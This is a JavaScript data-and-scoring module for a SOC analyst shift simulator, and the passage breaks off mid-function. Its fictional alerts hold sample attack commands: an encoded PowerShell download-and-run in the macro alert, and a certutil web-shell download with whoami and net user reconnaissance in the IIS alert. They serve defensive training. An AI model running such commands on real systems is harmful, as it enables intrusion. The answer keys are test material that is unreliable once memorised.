// SOC L1 shift simulator: a queue of fictional alerts that arrive on a simulated clock. The analyst works each
// one (classify, choose the action, rate severity, write the ticket note) before its SLA runs out, then gets a
// scored end-of-shift review. Everything here is pure data and pure functions; the page owns the clock and the DOM.
// All hosts, users, domains and IPs are invented (IPs from RFC 5737 documentation ranges or private ranges).

export const PROGRESS_KEY = "sockit-shiftsim";

/** Simulated seconds that pass per real second. 15× makes a 30-minute SLA last two real minutes. */
export const SPEED = 15;

/** Minutes from arrival allowed to close a ticket, by the severity the rule raised. */
export const SLA_MIN = { critical: 15, high: 30, medium: 60, low: 120 };

export const SEVERITIES = ["low", "medium", "high", "critical"];

export const DISPOSITIONS = {
  tp: { label: "True positive", hint: "Malicious or policy-breaking activity really happened." },
  btp: { label: "Benign true positive", hint: "The rule fired correctly, but the activity is authorised or expected." },
  fp: { label: "False positive", hint: "What the rule suspected did not happen." },
};

export const ACTIONS = {
  close: { label: "Close the ticket", hint: "No further action; record why." },
  escalate: { label: "Escalate to L2", hint: "Needs deeper investigation by the next tier." },
  contain: { label: "Escalate + request containment", hint: "Hand to L2/IR and ask for isolation, account disable or mail purge now." },
};

// PowerShell -EncodedCommand is base64 of UTF-16LE text.
function encodePs(text) {
  let bin = "";
  for (const ch of text) {
    const c = ch.charCodeAt(0);
    bin += String.fromCharCode(c & 0xff, c >> 8);
  }
  return btoa(bin);
}

const sprayLines = () => {
  const users = ["a.haddad", "b.okafor", "c.lindqvist", "d.mehta", "e.romero", "f.nasser", "g.tanaka", "h.osei", "i.petrov", "j.mendes"];
  return users.map((u, i) => `2026-12-29T02:${String(10 + i).padStart(2, "0")}:0${i % 10}Z  ${u}@corp.example  198.51.100.88  ${u === "j.mendes" ? "Success   0" : "Failure   50126 (invalid username or password)"}  ClientApp=IMAP4`).join("\n");
};

const bruteLines = () => {
  const out = [];
  for (let i = 0; i < 6; i++) out.push(`2026-12-29 01:4${i}:1${i}  EventID=4625  TargetUserName=svc-backup  LogonType=3  IpAddress=198.51.100.23  Status=0xC000006D  SubStatus=0xC000006A`);
  out.push("... 54 more identical 4625 events between 01:40 and 01:52 ...");
  out.push("2026-12-29 01:52:44  EventID=4624  TargetUserName=svc-backup  LogonType=3  IpAddress=198.51.100.23  WorkstationName=-  AuthenticationPackage=NTLM");
  return out.join("\n");
};

const beaconLines = () => {
  const out = [];
  let t = 0;
  for (let i = 0; i < 8; i++) {
    t += 60 + ((i * 7) % 5) - 2;
    const m = Math.floor(t / 60), s = t % 60;
    out.push(`2026-12-29T03:${String(m).padStart(2, "0")}:${String(s).padStart(2, "0")}Z  10.20.14.37 -> cdn-update.example (203.0.113.140:443)  GET /api/v2/ping  bytes_out=312 bytes_in=96  UA="Mozilla/4.0 (compatible)"`);
  }
  return out.join("\n");
};

/**
 * Each alert: what the SIEM shows (rule, source, severity, entity, summary), the evidence and enrichment an L1
 * would pull, and the answer key. `note` lists groups of words: a good ticket note mentions at least one word
 * from each group (the key indicators an L2 needs).
 */
export const ALERTS = [
  {
    id: "phish-payroll",
    rule: "User-reported phishing: credential lure",
    source: "Email gateway",
    severity: "medium",
    entity: { user: "m.farouk@corp.example", host: "FIN-LT-0142" },
    summary: "Mariam Farouk (Finance) reported an email asking staff to confirm payroll details before the new year.",
    evidence: [
      { title: "Reported message headers", tool: "email-header-analyzer", body: "From: \"HR Payroll\" <payroll@corp-hr-portal.example>\nReply-To: payroll.desk@mailbox-free.example\nTo: finance-team@corp.example\nSubject: Action required: confirm your payroll details by 31 Dec\nReceived: from mail.corp-hr-portal.example (203.0.113.61)\nAuthentication-Results: mx.corp.example; spf=fail smtp.mailfrom=corp-hr-portal.example; dkim=none; dmarc=fail header.from=corp-hr-portal.example" },
      { title: "Link in the body", tool: "url-unwrapper", body: "https://corp-hr-portal.example/sso/login?next=payroll&user=m.farouk%40corp.example" },
      { title: "Mail trace (same sender, last 2 hours)", body: "23 recipients in finance-team@corp.example\nProxy logs: 2 users opened the link (r.iyer, s.duarte); 1 submitted a POST to /sso/login (s.duarte)" },
    ],
    enrichment: [
      ["Sender domain age", "4 days (registered 2026-12-25)"],
      ["Our real HR portal", "hr.corp.example"],
      ["Threat intel", "No hits yet (new domain)"],
    ],
    answer: { disposition: "tp", action: "contain", severity: "high" },
    note: [["corp-hr-portal"], ["s.duarte", "submitted", "credential"], ["23", "recipients", "purge"]],
    attack: ["T1566.002"],
    explanation: "A lookalike domain registered four days ago, SPF/DMARC fail, a free-mail Reply-To and a fake login page: this is credential phishing. One user submitted the form, so it is no longer just a reported email. Severity rises to high, and you ask for containment straight away: purge the message from all 23 mailboxes, block the domain, and reset s.duarte's password and sessions.",
  },
  {
    id: "travel-vpn",
    rule: "Impossible travel: Doha → Amsterdam in 9 minutes",
    source: "Identity provider",
    severity: "medium",
    entity: { user: "k.alsayed@corp.example", ip: "198.51.100.200" },
    summary: "Two successful sign-ins for Khalid Alsayed 9 minutes apart from locations 4,900 km apart.",
    evidence: [
      { title: "Sign-in log", tool: "signin-log-analyzer", body: "2026-12-29T07:02:11Z  k.alsayed@corp.example  10.8.1.24       Doha, QA       Success  MFA=satisfied  Device=CORP-LT-0388 (compliant)\n2026-12-29T07:11:40Z  k.alsayed@corp.example  198.51.100.200  Amsterdam, NL  Success  MFA=satisfied  Device=CORP-LT-0388 (compliant)" },
    ],
    enrichment: [
      ["198.51.100.200", "Corporate VPN egress (ZTNA gateway, Amsterdam PoP)"],
      ["Device", "Same compliant corporate laptop for both sign-ins"],
      ["User", "Sales, based in Doha; no travel booked"],
    ],
    answer: { disposition: "fp", action: "close", severity: "low" },
    note: [["vpn", "ztna", "egress"], ["same device", "corp-lt-0388", "compliant"]],
    attack: ["T1078.004"],
    explanation: "The second sign-in is the corporate VPN's Amsterdam exit, from the same compliant laptop, with MFA. The user never left Doha, so the suspected 'travel' did not happen: a false positive. Close it, and suggest adding the VPN egress range to the rule's known-locations list.",
  },
  {
    id: "brute-svc",
    rule: "Brute force followed by successful logon",
    source: "Windows Security (SIEM)",
    severity: "high",
    entity: { user: "svc-backup", host: "FS-02", ip: "198.51.100.23" },
    summary: "60 failed logons for the service account svc-backup from one external IP, then a success.",
    evidence: [
      { title: "Security events on FS-02", tool: "windows-event-lookup", body: bruteLines() },
    ],
    enrichment: [
      ["198.51.100.23", "External, hosting provider; TI: listed for SMB/RDP scanning"],
      ["svc-backup", "Service account, member of Backup Operators; should only log on from BKP-01 (10.10.4.20)"],
      ["FS-02", "File server, exposed SMB through a firewall rule left from a migration"],
    ],
    answer: { disposition: "tp", action: "contain", severity: "critical" },
    note: [["svc-backup"], ["198.51.100.23"], ["4624", "success", "logged on"], ["disable", "reset", "isolate"]],
    attack: ["T1110.001", "T1078"],
    explanation: "Sixty 4625s with sub-status 0xC000006A (wrong password) for one account, then a 4624 network logon from the same external IP, means the password was guessed. A privileged service account logging on from the internet is critical. Request containment: disable or reset svc-backup, block the IP, and close the exposed SMB rule; L2 checks what the account did after 01:52.",
  },
  {
    id: "macro-ps",
    rule: "Office application spawned encoded PowerShell",
    source: "EDR",
    severity: "high",
    entity: { user: "l.nakamura", host: "HR-LT-0217" },
    summary: "WINWORD.EXE started powershell.exe with -EncodedCommand shortly after the user opened an attachment.",
    evidence: [
      { title: "Process chain", tool: "process-tree", body: "explorer.exe (4120)\n└─ WINWORD.EXE (6344)  \"C:\\Users\\l.nakamura\\Downloads\\Invoice_Dec_2026.docm\"\n   └─ powershell.exe (7012)  -nop -w hidden -EncodedCommand " + encodePs("Invoke-WebRequest -Uri http://203.0.113.9/update.bin -OutFile $env:TEMP\\update.bin; Start-Process $env:TEMP\\update.bin") },
      { title: "Encoded command (decode it)", tool: "powershell-decoder", body: encodePs("Invoke-WebRequest -Uri http://203.0.113.9/update.bin -OutFile $env:TEMP\\update.bin; Start-Process $env:TEMP\\update.bin") },
      { title: "Network", body: "HR-LT-0217 -> 203.0.113.9:80  GET /update.bin  200  412,288 bytes\nNew file: C:\\Users\\l.nakamura\\AppData\\Local\\Temp\\update.bin (unsigned PE)" },
    ],
    enrichment: [
      ["Attachment", "Invoice_Dec_2026.docm from billing@supplier-invoices.example (first contact)"],
      ["203.0.113.9", "No reputation; hosting provider"],
      ["EDR action", "Detected, not blocked (policy in audit mode for HR)"],
    ],
    answer: { disposition: "tp", action: "contain", severity: "critical" },
    note: [["winword", "macro", "docm"], ["203.0.113.9", "update.bin"], ["isolate", "hr-lt-0217"]],
    attack: ["T1566.001", "T1204.002", "T1059.001"],
    explanation: "A macro document started hidden PowerShell that downloaded and ran an unsigned executable: the payload has executed. That is critical, and the host must be isolated now, before L2 investigates. Note the hash/URL so the email can be purged from other mailboxes.",
  },
  {
    id: "scanner-approved",
    rule: "Internal port scan detected",
    source: "Network IDS",
    severity: "medium",
    entity: { host: "SEC-SCAN-01", ip: "10.20.5.15" },
    summary: "10.20.5.15 connected to 1,842 ports across 254 hosts in 10.30.0.0/24 within 12 minutes.",
    evidence: [
      { title: "IDS summary", body: "src=10.20.5.15 dst=10.30.0.1-254 dports=21,22,23,25,80,110,135,139,143,443,445,3389,... flows=1842 window=12m\nSignature: ET SCAN Nmap-like TCP SYN sweep" },
    ],
    enrichment: [
      ["10.20.5.15", "SEC-SCAN-01, the vulnerability scanner owned by the security team"],
      ["Change calendar", "CHG-5120: monthly authenticated scan of 10.30.0.0/24, 29 Dec 08:00–10:00"],
      ["Alert time", "08:14 (inside the window)"],
    ],
    answer: { disposition: "btp", action: "close", severity: "low" },
    note: [["chg-5120", "change"], ["scanner", "sec-scan-01", "vulnerability scan"]],
    attack: ["T1046"],
    explanation: "The scan really happened (the rule was right), but it is the approved vulnerability scanner inside its scheduled change window: a benign true positive. Close it with the change number, and suggest suppressing alerts from the scanner during approved windows.",
  },
  {
    id: "da-change",
    rule: "User added to a privileged group (Domain Admins)",
    source: "Windows Security (SIEM)",
    severity: "high",
    entity: { user: "t.mwangi", host: "DC-01" },
    summary: "t.mwangi was added to Domain Admins by a.karimi.",
    evidence: [
      { title: "Event 4728 on DC-01", tool: "windows-event-lookup", body: "2026-12-29 09:31:05  EventID=4728  A member was added to a security-enabled global group\nSubject: CORP\\a.karimi (IT Infrastructure Lead)\nMember: CN=Thabo Mwangi,OU=IT,DC=corp,DC=example\nGroup: CORP\\Domain Admins" },
    ],
    enrichment: [
      ["Change ticket", "CHG-5133 approved 28 Dec: 'Temporary DA for t.mwangi during DC upgrade 29–30 Dec', approver: IT manager"],
      ["a.karimi", "Usual admin for group changes; logged on from the admin jump host ADM-JH-01"],
      ["t.mwangi", "New IT infrastructure engineer"],
    ],
    answer: { disposition: "btp", action: "close", severity: "low" },
    note: [["chg-5133", "change"], ["temporary", "remove", "30 dec", "expiry"]],
    attack: ["T1098"],
    explanation: "Privileged group changes always deserve a look, but this one matches an approved change, done by the usual admin from the jump host. It is a benign true positive. A good note also records that the access is temporary, so someone checks it is removed after 30 Dec.",
  },
  {
    id: "beacon-cdn",
    rule: "Periodic outbound connections (possible C2 beacon)",
    source: "Proxy / NDR",
    severity: "high",
    entity: { host: "ENG-WS-0091", ip: "10.20.14.37" },
    summary: "ENG-WS-0091 calls cdn-update.example roughly every 60 seconds with tiny, identical requests.",
    evidence: [
      { title: "Proxy log", tool: "beacon-detector", body: beaconLines() },
    ],
    enrichment: [
      ["cdn-update.example", "Registered 11 days ago; TI: linked to a commodity loader's C2"],
      ["Prevalence", "Only this one host in the company talks to it"],
      ["User agent", "Outdated 'Mozilla/4.0 (compatible)', not used by any approved software"],
    ],
    answer: { disposition: "tp", action: "contain", severity: "high" },
    note: [["cdn-update.example", "203.0.113.140"], ["60", "beacon", "periodic"], ["eng-ws-0091", "isolate"]],
    attack: ["T1071.001"],
    explanation: "A steady 60-second rhythm with small identical requests, to a young domain that only one host contacts, with a fake user agent and a TI hit: a C2 beacon. Isolate the host and block the domain/IP; L2 looks for how it got there.",
  },
  {
    id: "mfa-fatigue",
    rule: "Multiple MFA push denials followed by approval",
    source: "Identity provider",
    severity: "high",
    entity: { user: "n.chowdhury@corp.example", ip: "203.0.113.77" },
    summary: "14 push notifications denied between 02:01 and 02:12, then one approved at 02:13.",
    evidence: [
      { title: "MFA log", tool: "signin-log-analyzer", body: "02:01–02:12  n.chowdhury@corp.example  203.0.113.77  MFA push  Denied  x14\n02:13:09    n.chowdhury@corp.example  203.0.113.77  MFA push  Approved\n02:13:15    n.chowdhury@corp.example  203.0.113.77  Sign-in   Success  App=Mail  Device=unregistered" },
      { title: "User callback (L1 phoned the user at 02:20)", body: "\"I kept getting prompts at 2 am and pressed approve to make them stop. I wasn't trying to log in.\"" },
    ],
    enrichment: [
      ["203.0.113.77", "Residential proxy network; never seen for this user"],
      ["User location", "Doha; asleep at the time"],
      ["After sign-in", "New inbox rule created at 02:16: move mail containing 'invoice' to RSS Feeds"],
    ],
    answer: { disposition: "tp", action: "contain", severity: "critical" },
    note: [["203.0.113.77"], ["mfa", "push", "fatigue"], ["inbox rule", "revoke", "reset"]],
    attack: ["T1621", "T1078"],
    explanation: "Repeated pushes until the tired user approves, from an unfamiliar proxy IP, and the user confirms it was not them: MFA fatigue that succeeded. The new inbox rule shows the attacker is already acting, so this is critical. Request containment: revoke sessions, reset the password, remove the inbox rule, and block the IP.",
  },
  {
    id: "eicar-test",
    rule: "Antivirus: malware detected and quarantined",
    source: "EDR",
    severity: "medium",
    entity: { user: "o.adeyemi", host: "SEC-LT-0007" },
    summary: "EICAR-Test-File detected in C:\\Temp\\av-check\\eicar.com and quarantined.",
    evidence: [
      { title: "Detection", body: "Threat: EICAR-Test-File (not a virus)\nFile: C:\\Temp\\av-check\\eicar.com  SHA256: 275a021bbfb6489e54d471899f7db9d1663fc695ec2fe2a2c4538aabf651fd0f\nAction: Quarantined  User: CORP\\o.adeyemi" },
    ],
    enrichment: [
      ["o.adeyemi", "Security engineer"],
      ["Team chat", "o.adeyemi, 10:02: 'running the monthly AV detection check on SEC-LT-0007'"],
      ["File", "EICAR is the industry-standard harmless antivirus test string"],
    ],
    answer: { disposition: "btp", action: "close", severity: "low" },
    note: [["eicar", "test"], ["o.adeyemi", "security team", "av check"]],
    attack: [],
    explanation: "EICAR is a harmless test file, quarantined on a security engineer's laptop during an announced AV check. The detection is correct but expected: a benign true positive. Close it and confirm the test was announced.",
  },
  {
    id: "exfil-leaver",
    rule: "Large upload to personal cloud storage",
    source: "Proxy / DLP",
    severity: "medium",
    entity: { user: "p.vance", host: "SAL-LT-0450" },
    summary: "4.2 GB uploaded to mega-share.example over 40 minutes from a sales laptop.",
    evidence: [
      { title: "Proxy summary", body: "2026-12-29 18:05–18:45  SAL-LT-0450 (p.vance) -> upload.mega-share.example  POST x 312  bytes_out=4,213,880,512\nDLP: 1,180 files matched 'Customer list' and 'Price book' labels" },
    ],
    enrichment: [
      ["p.vance", "Sales manager; resignation accepted, last day 31 Dec (HR record)"],
      ["mega-share.example", "Personal file-sharing service, blocked by policy for confidential data"],
      ["Prior uploads", "None in the past 90 days"],
    ],
    answer: { disposition: "tp", action: "escalate", severity: "high" },
    note: [["p.vance"], ["4.2", "gb", "mega-share"], ["customer", "dlp", "leaver", "resign"]],
    attack: ["T1567.002"],
    explanation: "A departing employee uploading 4.2 GB of labelled customer data to a personal service breaks policy and is likely data theft. It is a true positive and high severity, but insider cases go to L2 with HR and legal involved, so escalate rather than lock the account yourself. Do not contact the user.",
  },
  {
    id: "dns-vendor",
    rule: "Possible DNS tunnelling: long random subdomains",
    source: "DNS logs",
    severity: "medium",
    entity: { host: "many hosts", ip: "10.0.0.53" },
    summary: "High volume of TXT queries with 50+ character random-looking labels.",
    evidence: [
      { title: "DNS queries (sample)", tool: "dga-domain-scorer", body: "10.20.3.11  TXT  q7x2k9vd0m3p8s1z4a6c5b2n7e0r9t3y1u4i8o6.t.telemetry.edrvendor.example\n10.20.8.40  TXT  m3n8b1v6c4x9z2l7k5j0h8g3f1d6s4a9p2o7i5.t.telemetry.edrvendor.example\n10.40.1.19  TXT  a9s8d7f6g5h4j3k2l1z0x9c8v7b6n5m4q3w2e1.t.telemetry.edrvendor.example" },
    ],
    enrichment: [
      ["telemetry.edrvendor.example", "Our EDR vendor's documented telemetry channel (vendor KB 4471)"],
      ["Prevalence", "All 2,300 managed endpoints, since the EDR agent update on 27 Dec"],
      ["Volume per host", "~40 queries per hour, constant"],
    ],
    answer: { disposition: "fp", action: "close", severity: "low" },
    note: [["edrvendor", "edr", "vendor"], ["agent update", "all endpoints", "allowlist", "tune"]],
    attack: ["T1071.004"],
    explanation: "The subdomains look random, but they go to the EDR vendor's documented telemetry domain from every endpoint since the agent update. No tunnelling is happening: a false positive. Close it and ask for the vendor domain to be allowlisted in the rule.",
  },
  {
    id: "webshell-iis",
    rule: "Web server process spawned a command shell",
    source: "EDR",
    severity: "critical",
    entity: { host: "WEB-PUB-02", user: "IIS APPPOOL\\portal" },
    summary: "w3wp.exe on the public web server started cmd.exe, which ran whoami and net user.",
    evidence: [
      { title: "Process chain", tool: "process-tree", body: "w3wp.exe (2216)  -ap \"portal\"\n└─ cmd.exe (5530)  /c whoami\n└─ cmd.exe (5561)  /c net user /domain\n└─ cmd.exe (5602)  /c certutil -urlcache -f http://198.51.100.44/s.txt C:\\inetpub\\portal\\uploads\\s.aspx" },
      { title: "IIS log", tool: "web-log-analyzer", body: "2026-12-29 22:14:03 POST /portal/uploads/img_2291.aspx - 443 - 198.51.100.44 Mozilla/5.0 200\n2026-12-29 22:14:09 POST /portal/uploads/img_2291.aspx - 443 - 198.51.100.44 Mozilla/5.0 200\n2026-12-29 22:15:30 GET /portal/uploads/s.aspx - 443 - 198.51.100.44 Mozilla/5.0 200" },
    ],
    enrichment: [
      ["WEB-PUB-02", "Internet-facing customer portal; uploads folder should only hold images"],
      ["198.51.100.44", "No history with the portal before today"],
      ["Patch status", "Portal file-upload plugin 3 versions behind (known upload bypass)"],
    ],
    answer: { disposition: "tp", action: "contain", severity: "critical" },
    note: [["w3wp", "web shell", "webshell"], ["198.51.100.44"], ["uploads", ".aspx", "s.aspx"], ["isolate", "web-pub-02"]],
    attack: ["T1505.003", "T1059.003"],
    explanation: "An .aspx file in an image uploads folder receiving POSTs, and the IIS worker running whoami, net user and certutil downloads, is a web shell on an internet-facing server. Critical: request isolation (or take the site offline) immediately, block the IP, and preserve the uploads folder for L2.",
  },
  {
    id: "spray-imap",
    rule: "Password spray: one IP, many accounts",
    source: "Identity provider",
    severity: "high",
    entity: { ip: "198.51.100.88", user: "j.mendes@corp.example" },
    summary: "One IP tried 40 accounts with one or two attempts each over legacy IMAP; one sign-in succeeded.",
    evidence: [
      { title: "Sign-in log (first 10 of 40 accounts)", tool: "signin-log-analyzer", body: sprayLines() },
    ],
    enrichment: [
      ["198.51.100.88", "TI: known password-spray infrastructure"],
      ["Legacy auth", "IMAP still enabled for 60 mailboxes (exception list)"],
      ["j.mendes", "Mailbox accessed over IMAP at 02:19; 1,400 messages downloaded"],
    ],
    answer: { disposition: "tp", action: "contain", severity: "high" },
    note: [["198.51.100.88"], ["j.mendes"], ["spray", "imap", "legacy"], ["reset", "revoke", "block"]],
    attack: ["T1110.003"],
    explanation: "Many accounts, few attempts each, from one IP with a spray reputation is a password spray, and j.mendes's password worked, followed by a mailbox download. Contain: reset j.mendes, revoke sessions, block the IP, and push to disable legacy IMAP.",
  },
  {
    id: "rare-updater",
    rule: "Rare process executed from user AppData",
    source: "EDR",
    severity: "low",
    entity: { host: "MKT-LT-0322", user: "q.reyes" },
    summary: "ChatDeskUpdate.exe ran from C:\\Users\\q.reyes\\AppData\\Local\\ChatDesk\\.",
    evidence: [
      { title: "Process details", body: "Image: C:\\Users\\q.reyes\\AppData\\Local\\ChatDesk\\ChatDeskUpdate.exe\nParent: ChatDesk.exe\nSigner: ChatDesk Ltd (valid signature)\nSHA256: 9f2c6c1b0e4a7d58b3f1e6a2c9d0b7e5a4f3c2d1e0b9a8f7e6d5c4b3a2f1e0d9" },
    ],
    enrichment: [
      ["ChatDesk", "Approved chat app, deployed to 400 laptops by IT"],
      ["Hash prevalence", "Same hash on 386 hosts this week; vendor release 6.2 published 28 Dec"],
      ["Network", "Only contacts update.chatdesk.example (vendor CDN)"],
    ],
    answer: { disposition: "fp", action: "close", severity: "low" },
    note: [["signed", "signature", "chatdesk"], ["386", "prevalence", "release", "approved"]],
    attack: ["T1036"],
    explanation: "A validly signed updater for an approved app, with the same hash on hundreds of hosts after a vendor release: nothing suspicious happened, so it is a false positive. The 'rare' part is just a new version. Close it.",
  },
];

/**
 * The campaign: a tutorial, then easy, intermediate and hard levels. Each level lists which alerts arrive and
 * when (minutes after the shift starts), and its `rules` say which training aids are on. Climbing the levels
 * takes the aids away one by one: multiple choice becomes the full ticket form, hints start to cost points and
 * then disappear, highlights and suggested searches go, the coach goes quiet, the evidence cards vanish (you
 * find it with the log search) and the SLAs tighten.
 */
export const TIERS = {
  tutorial: { label: "Tutorial", blurb: "A guided walkthrough of one alert." },
  easy: { label: "Easy", blurb: "Multiple choice, free hints and highlights." },
  intermediate: { label: "Intermediate", blurb: "The full ticket form; hints cost points." },
  hard: { label: "Hard", blurb: "No hints, no coach, evidence only through the log search." },
};

const AIDS = {
  choice: { mode: "choice", severity: false, note: false, hints: "free", highlight: true, queries: true, coach: true, evidence: true, sla: false, slaFactor: 1, pause: true },
  ticket: { mode: "ticket", severity: true, note: true, hints: "paid", highlight: false, queries: true, coach: true, evidence: true, sla: true, slaFactor: 1, pause: true },
  raw: { mode: "ticket", severity: true, note: true, hints: "off", highlight: false, queries: false, coach: false, evidence: false, sla: true, slaFactor: 1, pause: true },
};

/** Points taken off a ticket for each hint revealed when hints are "paid". */
export const HINT_COST = 5;

/** Best score needed on a level to unlock the next one. */
export const UNLOCK_AT = 60;

export const LEVELS = [
  { id: "tutorial", tier: "tutorial", name: "Your first alert", blurb: "A guided tour of the queue, the log search, hints and the ticket, with one phishing report.", tutorial: true,
    queue: [["phish-payroll", 0]], rules: { ...AIDS.choice } },
  { id: "easy-1", tier: "easy", name: "First day", blurb: "Three alerts, no clock pressure. Pick the right call from four options.",
    queue: [["eicar-test", 0], ["travel-vpn", 2], ["macro-ps", 5]], rules: { ...AIDS.choice } },
  { id: "easy-2", tier: "easy", name: "Morning queue", blurb: "Four alerts and the SLA timers switch on, at double the normal time.",
    queue: [["scanner-approved", 0], ["brute-svc", 2], ["rare-updater", 6], ["dns-vendor", 10]], rules: { ...AIDS.choice, sla: true, slaFactor: 2 } },
  { id: "int-1", tier: "intermediate", name: "Day shift", blurb: "Six alerts with the full ticket: disposition, action, severity and a note. Hints cost 5 points.",
    queue: [["travel-vpn", 0], ["da-change", 3], ["beacon-cdn", 7], ["rare-updater", 10], ["mfa-fatigue", 14], ["eicar-test", 18]], rules: { ...AIDS.ticket, slaFactor: 1.5 } },
  { id: "int-2", tier: "intermediate", name: "Busy afternoon", blurb: "Eight alerts at real SLAs. No suggested searches: write your own queries.",
    queue: [["phish-payroll", 0], ["da-change", 2], ["scanner-approved", 5], ["beacon-cdn", 8], ["exfil-leaver", 12], ["dns-vendor", 15], ["webshell-iis", 19], ["rare-updater", 23]], rules: { ...AIDS.ticket, queries: false } },
  { id: "hard-1", tier: "hard", name: "Night shift", blurb: "Ten alerts. No hints or coach, and no evidence cards: everything comes from the log search.",
    queue: [["dns-vendor", 0], ["brute-svc", 1], ["exfil-leaver", 4], ["scanner-approved", 6], ["spray-imap", 9], ["rare-updater", 12], ["macro-ps", 14], ["mfa-fatigue", 17], ["travel-vpn", 21], ["da-change", 24]], rules: { ...AIDS.raw } },
  { id: "hard-2", tier: "hard", name: "Bad night", blurb: "Twelve alerts in bursts, SLAs cut by a quarter and no pause button. Prioritise or breach.",
    queue: [["rare-updater", 0], ["brute-svc", 1], ["mfa-fatigue", 3], ["dns-vendor", 4], ["spray-imap", 7], ["eicar-test", 9], ["webshell-iis", 11], ["beacon-cdn", 13], ["da-change", 16], ["macro-ps", 18], ["exfil-leaver", 22], ["travel-vpn", 25]], rules: { ...AIDS.raw, slaFactor: 0.75, pause: false } },
];

/** The training aids a level gives, as short labels for the level card (on = still helping you). */
export function aidList(rules) {
  return [
    ["Multiple choice", rules.mode === "choice"],
    [rules.hints === "paid" ? `Hints (−${HINT_COST} each)` : "Free hints", rules.hints !== "off"],
    ["Highlighted indicators", rules.highlight],
    ["Suggested searches", rules.queries],
    ["Evidence cards", rules.evidence],
    ["Coach after each ticket", rules.coach],
    [rules.sla ? (rules.slaFactor === 1 ? "Normal SLAs" : rules.slaFactor > 1 ? `SLAs ×${rules.slaFactor}` : `SLAs cut to ×${rules.slaFactor}`) : "No SLA timers", !rules.sla || rules.slaFactor > 1],
    ["Pause", rules.pause],
  ];
}

export const alertById = (id) => ALERTS.find((a) => a.id === id);
export const levelById = (id) => LEVELS.find((l) => l.id === id);

/** SLA in minutes for an alert under a level's rules (Infinity when the level has no SLA timers). */
export const slaMinutes = (alert, rules = AIDS.ticket) => (rules.sla ? SLA_MIN[alert.severity] * rules.slaFactor : Infinity);

/** A level is open if it is one of the first two or the previous level's best score reached UNLOCK_AT. */
export function isUnlocked(progress, levelId) {
  const i = LEVELS.findIndex((l) => l.id === levelId);
  if (i < 0) return false;
  return i <= 1 || (progress.best[LEVELS[i - 1].id] ?? -1) >= UNLOCK_AT;
}

/** Score one note: the share of indicator groups it mentions (0..1). Notes under 20 characters score 0. */
export function noteCoverage(alert, note) {
  const text = String(note ?? "").toLowerCase();
  if (text.trim().length < 20) return { ratio: 0, missing: alert.note.map((g) => g[0]) };
  const missing = alert.note.filter((g) => !g.some((w) => text.includes(w.toLowerCase()))).map((g) => g[0]);
  return { ratio: (alert.note.length - missing.length) / alert.note.length, missing };
}

/** Full marks for each part of a ticket. Parts a level does not ask for are left out and the rest scaled to 100. */
export const PART_MAX = { disposition: 40, action: 25, severity: 15, note: 10, sla: 10 };

/**
 * Score one ticket out of 100.
 * ticket = { disposition, action, severity, note, hints }; minutes = time from arrival to submit (simulated).
 * A ticket of null means the alert was left in the queue at the end of the shift.
 * rules (from the level) decide which parts count; the default is the full ticket at normal SLAs.
 */
export function scoreTicket(alert, ticket, minutes, rules = AIDS.ticket) {
  const key = alert.answer;
  const counted = Object.keys(PART_MAX).filter((p) => (p === "severity" ? rules.severity : p === "note" ? rules.note : p === "sla" ? rules.sla : true));
  const zero = Object.fromEntries(counted.map((p) => [p, 0]));
  if (!ticket) {
    return { total: 0, parts: zero, max: Object.fromEntries(counted.map((p) => [p, PART_MAX[p]])), flags: [key.disposition === "tp" ? "missed-incident" : "unworked"], missing: [], penalty: 0 };
  }
  const flags = [];
  const got = {};
  got.disposition = ticket.disposition === key.disposition ? 40 : 0;
  if (key.disposition === "tp" && ticket.disposition !== "tp") flags.push("missed-incident");
  if (key.disposition !== "tp" && ticket.disposition === "tp") flags.push("over-escalation");
  const escalating = (a) => a === "escalate" || a === "contain";
  got.action = ticket.action === key.action ? 25 : escalating(ticket.action) && escalating(key.action) ? 12 : 0;
  if (key.action === "contain" && ticket.action !== "contain") flags.push("no-containment");
  const gap = Math.abs(SEVERITIES.indexOf(ticket.severity) - SEVERITIES.indexOf(key.severity));
  got.severity = gap === 0 ? 15 : gap === 1 ? 7 : 0;
  const cov = noteCoverage(alert, ticket.note);
  got.note = Math.round(10 * cov.ratio);
  const withinSla = Number.isFinite(minutes) && minutes <= slaMinutes(alert, rules);
  if (rules.sla && !withinSla) flags.push("sla-breach");
  got.sla = withinSla ? 10 : 0;
  const parts = Object.fromEntries(counted.map((p) => [p, got[p]]));
  const max = Object.fromEntries(counted.map((p) => [p, PART_MAX[p]]));
  const earned = counted.reduce((n, p) => n + parts[p], 0);
  const possible = counted.reduce((n, p) => n + max[p], 0);
  const penalty = rules.hints === "paid" ? HINT_COST * (ticket.hints ?? 0) : 0;
  const total = Math.max(0, Math.round((100 * earned) / possible) - penalty);
  return { total, parts, max, flags, missing: rules.note ? cov.missing : [], penalty };
}

export function gradeFor(percent) {
  return percent >= 90 ? "A" : percent >= 80 ? "B" : percent >= 70 ? "C" : percent >= 60 ? "D" : "F";
}

/** Sum up a shift. results: [{ alert, ticket, minutes }] for every alert in the shift (ticket null if unworked). */
export function shiftReport(results, rules = AIDS.ticket) {
  const scored = results.map((r) => ({ ...r, score: scoreTicket(r.alert, r.ticket, r.minutes, rules) }));
  const total = scored.reduce((n, r) => n + r.score.total, 0);
  const percent = scored.length ? Math.round(total / scored.length) : 0;
  const worked = scored.filter((r) => r.ticket);
  const count = (flag) => scored.filter((r) => r.score.flags.includes(flag)).length;
  return {
    results: scored,
    percent,
    grade: gradeFor(percent),
    worked: worked.length,
    correct: worked.filter((r) => r.score.parts.disposition === 40).length,
    missedIncidents: count("missed-incident"),
    slaBreaches: count("sla-breach"),
    overEscalations: count("over-escalation"),
  };
}

/** A shift handover note in the plain style L1 teams paste into chat or the shift log. */
export function handoverText(level, report) {
  const lines = [`Shift handover: ${level.name} (SOCkit simulator)`, `Alerts: ${report.results.length}, worked ${report.worked}, score ${report.percent}% (${report.grade})`, ""];
  const open = report.results.filter((r) => r.ticket && r.ticket.action !== "close");
  const closed = report.results.filter((r) => r.ticket && r.ticket.action === "close");
  const left = report.results.filter((r) => !r.ticket);
  if (open.length) {
    lines.push("Escalated / needs follow-up:");
    for (const r of open) lines.push(`- [${r.ticket.severity.toUpperCase()}] ${r.alert.rule} (${entityLine(r.alert)}): ${ACTIONS[r.ticket.action].label}. ${r.ticket.note.trim()}`);
    lines.push("");
  }
  if (closed.length) {
    lines.push("Closed:");
    for (const r of closed) lines.push(`- ${r.alert.rule}: ${DISPOSITIONS[r.ticket.disposition].label}. ${r.ticket.note.trim()}`);
    lines.push("");
  }
  if (left.length) {
